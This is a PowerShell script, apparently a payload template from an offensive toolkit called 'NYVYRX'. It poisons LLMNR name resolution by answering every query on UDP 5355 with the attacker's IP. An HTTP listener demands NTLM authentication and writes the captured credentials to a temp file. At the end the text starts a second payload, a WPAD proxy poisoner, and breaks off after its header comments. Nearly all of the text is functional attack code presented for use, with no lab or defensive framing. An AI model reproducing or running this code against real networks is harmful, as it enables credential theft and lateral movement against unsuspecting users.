# NYVYRX LLMNR Spoofer - poisons name resolution + captures NTLMv2 hashes
# Listens on UDP 5355, responds to ALL LLMNR queries with our IP.
# Victims authenticate via SMB/HTTP → we capture NTLMv2 challenge/response.
# Requires: Administrator (raw sockets)

$captureIP = '{{{POTATO_CMD}}}'
if (-not $captureIP -or $captureIP -notmatch '\d+\.\d+\.\d+\.\d+') {
    $captureIP = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.InterfaceAlias -notlike "*Loopback*" -and $_.PrefixLength -lt 32 } | Select-Object -First 1).IPAddress
}

Write-Host "[LLMNR] Spoofing as $captureIP - listening on UDP 5355"
Write-Host "[LLMNR] Captured hashes → $env:TEMP\nyvyrx_llmnr_hashes.txt"

$endpoint = New-Object System.Net.IPEndPoint([System.Net.IPAddress]::Any, 5355)
$listener = New-Object System.Net.Sockets.UdpClient
$listener.Client.Bind($endpoint)
$listener.JoinMulticastGroup([System.Net.IPAddress]::Parse("224.0.0.252"))
$listener.Client.ReceiveTimeout = 1000

# HTTP hash capture thread
$httpListener = New-Object System.Net.HttpListener
$httpListener.Prefixes.Add("http://+:{0}/" -f (Get-Random -Min 8080 -Max 8099))
$httpListener.Start()

$hashFile = "$env:TEMP\nyvyrx_llmnr_hashes.txt"
"" | Out-File $hashFile

$httpJob = Start-Job -ScriptBlock {
    $h = $using:httpListener
    $hf = $using:hashFile
    while ($h.IsListening) {
        try {
            $ctx = $h.GetContext()
            $auth = $ctx.Request.Headers["Authorization"]
            if ($auth -and $auth -match "NTLM") {
                $line = "$(Get-Date -Format 'HH:mm:ss') | HTTP | $($ctx.Request.RemoteEndPoint.Address) | NTLM: $($auth.Substring(0,[Math]::Min(80,$auth.Length)))"
                Add-Content $hf -Value $line
                Write-Host "  [CAPTURE] $line"
            }
            $resp = $ctx.Response
            $resp.StatusCode = 401
            $resp.AddHeader("WWW-Authenticate","NTLM")
            $resp.Close()
        } catch {}
    }
}

Write-Host "[LLMNR] HTTP hash listener on port $(([System.Uri]$httpListener.Prefixes[0]).Port)"
Write-Host "[LLMNR] Running... Press Ctrl+C to stop"

# Main spoof loop
$running = $true
try {
    while ($running) {
        try {
            $remote = New-Object System.Net.IPEndPoint([System.Net.IPAddress]::Any, 0)
            $data = $listener.Receive([ref]$remote)
            if ($data.Length -gt 12) {
                # Quick LLMNR query parse
                $qname = [Text.Encoding]::ASCII.GetString($data[12..($data.Length-5)]).Trim("`0")
                if ($qname.Length -gt 1) {
                    Write-Host "  [LLMNR] Query: $qname from $($remote.Address) → spoofing as $captureIP"
                    # Build LLMNR response (simplified)
                    $resp = New-Object byte[] ($data.Length + 16)
                    [Array]::Copy($data, 0, $resp, 0, 2)
                    $resp[2] = 0x80; $resp[3] = 0x00  # Response flags
                    $resp[4] = 0x00; $resp[5] = 0x01  # Answer count = 1
                    $resp[6] = 0x00; $resp[7] = 0x00
                    [Array]::Copy($data, 4, $resp, 8, $data.Length - 4)
                    # Answer section
                    $qlen = $data.Length - 4
                    $resp[$qlen + 12] = 0xC0; $resp[$qlen + 13] = 0x0C
                    $resp[$qlen + 14] = 0x00; $resp[$qlen + 15] = 0x01  # Type A
                    $resp[$qlen + 16] = 0x00; $resp[$qlen + 17] = 0x01  # Class IN
                    $resp[$qlen + 18] = 0x00; $resp[$qlen + 19] = 0x00; $resp[$qlen + 20] = 0x00; $resp[$qlen + 21] = 0x1E  # TTL 30
                    $resp[$qlen + 22] = 0x00; $resp[$qlen + 23] = 0x04  # RDLength = 4
                    $ipbytes = [System.Net.IPAddress]::Parse($captureIP).GetAddressBytes()
                    $resp[$qlen + 24] = $ipbytes[0]; $resp[$qlen + 25] = $ipbytes[1]
                    $resp[$qlen + 26] = $ipbytes[2]; $resp[$qlen + 27] = $ipbytes[3]
                    $listener.Send($resp, $resp.Length, $remote)
                }
            }
        } catch [System.Net.Sockets.SocketException] {
            if ($_.Exception.SocketErrorCode -eq 'TimedOut') { continue }
            break
        }
    }
} finally {
    $listener.Close()
    $httpListener.Stop()
    $httpJob | Stop-Job -ErrorAction SilentlyContinue
    Write-Host "[LLMNR] Stopped. Hashes: $hashFile"
    if (Test-Path $hashFile) { Write-Host (Get-Content $hashFile -Raw) }
}
'''

_WIN_WPAD_POISON = r'''
# NYVYRX WPAD Poisoner - hijacks proxy autodiscover + captures HTTP traffic
# Responds to WPAD DNS/LLMNR queries, serves wpad.dat via HTTP,
# redirecting victim browser traffic through us.
